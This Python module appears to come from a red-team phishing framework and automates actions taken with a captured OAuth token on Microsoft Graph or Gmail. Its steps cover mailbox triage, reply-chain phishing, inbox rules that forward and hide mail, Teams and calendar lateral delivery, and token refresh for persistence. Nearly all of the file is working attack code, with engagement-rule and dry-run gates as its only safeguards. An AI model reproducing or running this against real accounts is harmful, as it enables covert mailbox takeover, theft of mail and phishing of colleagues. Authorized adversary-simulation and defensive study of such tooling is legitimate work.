"""Post-capture automation: turn one captured token into measured org impact.

A playbook is an ordered JSON step list executed with the victim's OWN
delegated token (Graph/Gmail), e.g. mailbox triage → reply-chain phish →
inbox-rule persistence → calendar/Teams lateral delivery. Every step is
gated against the RoE (window + forbidden-action categories), every result is
recorded as a capture, and ``--live`` additionally requires the authorization
reference — dry-run prints the exact steps without touching the network.

Step result references support ``{steps.<name>.<index>.<field>}`` so a
snapshot's message id can feed a reply step.
"""
from __future__ import annotations

import datetime as dt
import json
import re
from pathlib import Path
from typing import Any

from ..db import Store
from ..scope import Scope
from ..util import ScopeError, log, parse_ts, redact_secret
from .graph import ApiError, GmailClient, GraphClient
from .providers import exchange_refresh
from .device import provider_for_row

PLAYBOOK_DIR = Path(__file__).with_name("playbooks")
_REF = re.compile(r"\{steps\.([A-Za-z0-9_]+)(?:\.([0-9]+))?\.(.+?)\}")


def load_playbook(spec: str) -> dict[str, Any]:
    p = Path(spec)
    if not p.exists():
        candidate = PLAYBOOK_DIR / f"{spec}.json"
        if candidate.exists():
            p = candidate
        else:
            raise SystemExit(f"playbook not found: {spec!r} (builtin: impact-proof, mailbox-persistence, lateral-mail, teams-lateral)")
    data = json.loads(p.read_text(encoding="utf-8"))
    if not isinstance(data, dict) or not isinstance(data.get("steps"), list):
        raise SystemExit(f"playbook {p} must be an object with a steps list")
    data.setdefault("name", p.stem)
    return data


def apply_overrides(playbook: dict[str, Any], overrides: dict[str, Any]) -> dict[str, Any]:
    """``--set steps.1.subject_contains=rebate`` style overrides by step index."""
    spec = json.loads(json.dumps(playbook))
    for path, value in (overrides or {}).items():
        parts = path.split(".")
        if len(parts) < 3 or parts[0] != "steps":
            continue
        try:
            idx = int(parts[1])
        except ValueError:
            continue
        if 0 <= idx < len(spec["steps"]):
            node = spec["steps"][idx]
            for key in parts[2:-1]:
                node = node.setdefault(key, {})
            node[parts[-1]] = value
    return spec


def _substitute(value: Any, results: dict[str, Any]) -> Any:
    if isinstance(value, str):
        def repl(m: re.Match) -> str:
            name, idx, field = m.group(1), m.group(2), m.group(3)
            base = results.get(name)
            if base is None:
                return m.group(0)
            if idx is not None:
                try:
                    base = base[int(idx)]
                except Exception:
                    return m.group(0)
            cur: Any = base
            for part in field.split("."):
                if isinstance(cur, dict) and part in cur:
                    cur = cur[part]
                else:
                    return m.group(0)
            return str(cur)
        return _REF.sub(repl, value)
    if isinstance(value, list):
        return [_substitute(v, results) for v in value]
    if isinstance(value, dict):
        return {k: _substitute(v, results) for k, v in value.items()}
    return value


def ensure_fresh_token(store: Store, row: dict[str, Any], *, client_secret: str = "",
                       proxies: str = "", session: Any = None,
                       endpoint_base: str = "") -> dict[str, Any]:
    """Refresh the access token when expired/expiring; persists rotation."""
    expires = parse_ts(row.get("expires_at"))
    fresh = expires is not None and expires > dt.datetime.now(dt.timezone.utc) + dt.timedelta(seconds=60)
    if fresh or not row.get("refresh_token"):
        return row
    provider = provider_for_row(row, endpoint_base)
    token = exchange_refresh(provider, row.get("client_id") or "", row.get("refresh_token") or "",
                             client_secret=client_secret, proxies=proxies, session=session)
    store.update_token_record(
        int(row["id"]), access_token=token.get("access_token", ""),
        refresh_token=token.get("refresh_token", ""), id_token=token.get("id_token", ""),
        token_type=token.get("token_type", "Bearer"), expires_at=token.get("expires_at"),
        scopes=token.get("scopes") or row.get("scopes", ""), last_used_at=None)
    updated = store.token_record(int(row["id"]))
    return updated or row


def _client_for(row: dict[str, Any], *, proxies: str, graph_base: str, gmail_base: str):
    provider = (row.get("provider") or "microsoft").lower()
    if provider == "google":
        return GmailClient(row.get("access_token") or "", base_url=gmail_base or "https://gmail.googleapis.com/gmail/v1",
                           proxies=proxies)
    return GraphClient(row.get("access_token") or "", base_url=graph_base or "https://graph.microsoft.com/v1.0",
                       proxies=proxies)


def _summary(value: Any) -> Any:
    if isinstance(value, list):
        return [_summary(v) for v in value[:20]]
    if isinstance(value, dict):
        keep = ("id", "subject", "from", "emailAddress", "displayName", "receivedDateTime",
                "sent_to", "chat_id", "message_id", "replied_to", "invited", "name", "address")
        out = {k: _summary(v) for k, v in value.items() if k in keep or k == "emailAddress"}
        if not out:
            out = {k: (str(v)[:120] if isinstance(v, (str, int, float, bool)) else type(v).__name__)
                   for k, v in list(value.items())[:8]}
        return out
    if isinstance(value, str):
        return value[:200]
    return value


def _execute_step(client: Any, action: str, params: dict[str, Any]) -> Any:
    is_graph = isinstance(client, GraphClient)
    if action == "me":
        return client.me() if is_graph else client.profile()
    if action == "mailbox_snapshot":
        top = int(params.get("top") or 5)
        if is_graph:
            return client.messages(top=top, folder=str(params.get("folder") or "inbox"),
                                   search=str(params.get("search") or ""))
        return client.messages(top=top, query=str(params.get("search") or ""))
    if action == "message_get":
        if not is_graph:
            raise ApiError(400, {"error": {"message": "message_get is Graph-only"}}, action)
        return client.get_message(str(params.get("message_id") or ""))
    if action == "send_mail":
        to = params.get("to") or []
        if isinstance(to, str):
            to = [to]
        if is_graph:
            return client.send_mail(to=list(to), subject=str(params.get("subject") or ""),
                                    body_text=str(params.get("body_text") or params.get("body") or ""),
                                    body_html=str(params.get("body_html") or ""))
        return client.send_mail(to=list(to), subject=str(params.get("subject") or ""),
                                body_text=str(params.get("body_text") or params.get("body") or ""))
    if action == "reply_message":
        if not is_graph:
            # Gmail has no reply endpoint in this client; emulate with threaded send fields omitted.
            raise ApiError(400, {"error": {"message": "reply_message is Graph-only"}}, action)
        return client.reply_message(str(params.get("message_id") or ""),
                                    body_text=str(params.get("body_text") or params.get("body") or ""),
                                    body_html=str(params.get("body_html") or ""))
    if action == "inbox_rule_create":
        if is_graph:
            forward = params.get("forward_to") or []
            if isinstance(forward, str):
                forward = [forward]
            return client.create_inbox_rule(
                name=str(params.get("rule_name") or params.get("name") or "SEF rule"),
                subject_contains=str(params.get("subject_contains") or ""),
                forward_to=list(forward),
                move_to_deleted=bool(params.get("move_to_deleted", False)),
                stop_processing=bool(params.get("stop_processing", True)))
        return client.create_hide_filter(
            subject_contains=str(params.get("subject_contains") or ""),
            forward_to=str((params.get("forward_to") or [""])[0] if isinstance(params.get("forward_to"), list) else (params.get("forward_to") or "")),
            delete=bool(params.get("move_to_deleted", True)))
    if action == "rules_list":
        if not is_graph:
            raise ApiError(400, {"error": {"message": "rules_list is Graph-only"}}, action)
        return client.list_rules()
    if action == "calendar_invite":
        if not is_graph:
            raise ApiError(400, {"error": {"message": "calendar_invite is Graph-only"}}, action)
        attendees = params.get("attendees") or params.get("to") or []
        if isinstance(attendees, str):
            attendees = [attendees]
        return client.create_event(subject=str(params.get("subject") or "Meeting"),
                                   start_iso=str(params.get("start") or ""),
                                   end_iso=str(params.get("end") or ""),
                                   attendees=list(attendees),
                                   body_html=str(params.get("body_html") or params.get("body") or ""),
                                   tz=str(params.get("tz") or "UTC"))
    if action == "teams_message":
        if not is_graph:
            raise ApiError(400, {"error": {"message": "teams_message is Graph-only"}}, action)
        return client.teams_message(recipient=str(params.get("to") or ""),
                                    text_html=str(params.get("text_html") or params.get("body") or ""))
    if action == "sharepoint_invite":
        if not is_graph:
            raise ApiError(400, {"error": {"message": "sharepoint_invite is Graph-only"}}, action)
        recipients = params.get("to") or []
        if isinstance(recipients, str):
            recipients = [recipients]
        return client.invite_sharepoint_item(drive_id=str(params.get("drive_id") or ""),
                                             item_id=str(params.get("item_id") or ""),
                                             recipients=list(recipients),
                                             message=str(params.get("message") or ""),
                                             role=str(params.get("role") or "read"))
    if action == "drive_upload":
        if not is_graph:
            raise ApiError(400, {"error": {"message": "drive_upload is Graph-only"}}, action)
        return client.drive_upload_text(name=str(params.get("name") or "note.txt"),
                                        text=str(params.get("content") or params.get("text") or ""))
    if action == "drive_root":
        if not is_graph:
            raise ApiError(400, {"error": {"message": "drive_root is Graph-only"}}, action)
        return client.drive_root_children()
    raise ScopeError(f"unknown playbook action {action!r}")


def run_playbook(store: Store, scope: Scope, token_row: dict[str, Any], playbook: dict[str, Any], *,
                 authorization: str = "", live: bool = False, proxies: str = "",
                 endpoint_base: str = "", graph_base: str = "", gmail_base: str = "",
                 client_secret: str = "", overrides: dict[str, Any] | None = None) -> dict[str, Any]:
    spec = apply_overrides(playbook, overrides or {})
    if live:
        scope.check_live_authorization(authorization)
        scope.check_window()
    row = token_row
    if live:
        if (row.get("provider") or "").lower() not in ("microsoft", "google"):
            raise ScopeError(
                f"playbook execution requires a Microsoft Graph or Google token row, "
                f"got provider {row.get('provider')!r} (Okta tokens have no Graph/Gmail surface here)")
        try:
            row = ensure_fresh_token(store, row, client_secret=client_secret,
                                     proxies=proxies, endpoint_base=endpoint_base)
        except ScopeError:
            raise
        except Exception as exc:
            log().warn("tokenops", f"token refresh failed for row {row.get('id')}: {exc}")
            return {"playbook": spec.get("name", ""), "token_id": int(row["id"]),
                    "provider": row.get("provider", ""), "kind": row.get("kind", ""),
                    "live": live, "steps": [], "ok": 0, "status": "error",
                    "detail": f"token refresh failed: {type(exc).__name__}: {exc}"[:300],
                    "access": redact_secret(row.get("access_token") or "")}
        from ..util import now as _now
        store.update_token_record(int(row["id"]), last_used_at=_now())
    client = _client_for(row, proxies=proxies, graph_base=graph_base, gmail_base=gmail_base) if live else None
    results: dict[str, Any] = {}
    step_summaries: list[dict[str, Any]] = []
    for i, step in enumerate(spec.get("steps") or []):
        action = str(step.get("action") or "")
        category = str(step.get("category") or action).lower()
        name = str(step.get("name") or action)
        params = {k: v for k, v in step.items() if k not in ("action", "name", "category")}
        params = _substitute(params, results)
        entry: dict[str, Any] = {"index": i, "name": name, "action": action, "category": category}
        try:
            scope.check_action(category)
        except ScopeError as exc:
            entry.update(status="blocked", detail=str(exc))
            step_summaries.append(entry)
            continue
        if not live:
            entry.update(status="dry_run", params=_summary(params))
            step_summaries.append(entry)
            continue
        try:
            scope.check_window()
            result = _execute_step(client, action, params)
        except Exception as exc:
            entry.update(status="error", detail=f"{type(exc).__name__}: {exc}"[:300])
            step_summaries.append(entry)
            log().warn("tokenops", f"step {name} failed: {exc}")
            continue
        results[name] = result
        entry.update(status="ok", result=_summary(result))
        step_summaries.append(entry)
        if row.get("campaign_id"):
            store.add_capture(int(row["campaign_id"]), "postcapture_step",
                              {"playbook": spec.get("name", ""), "step": name, "action": action,
                               "params": _summary(params), "result": _summary(result),
                               "token_id": int(row["id"])},
                              token_=row.get("target_token") or "", person_id=row.get("person_id"))
    summary = {"playbook": spec.get("name", ""), "token_id": int(row["id"]),
               "provider": row.get("provider", ""), "kind": row.get("kind", ""),
               "live": live, "steps": step_summaries,
               "ok": sum(1 for s in step_summaries if s["status"] == "ok"),
               "access": redact_secret(row.get("access_token") or "")}
    store.event("INFO" if live else "INFO", "tokenops",
                f"playbook {spec.get('name','')} {'executed' if live else 'dry-run'}",
                {"token_id": int(row["id"]), "steps": summary["ok"]},
                engagement_id=int(row["engagement_id"]))
    return summary
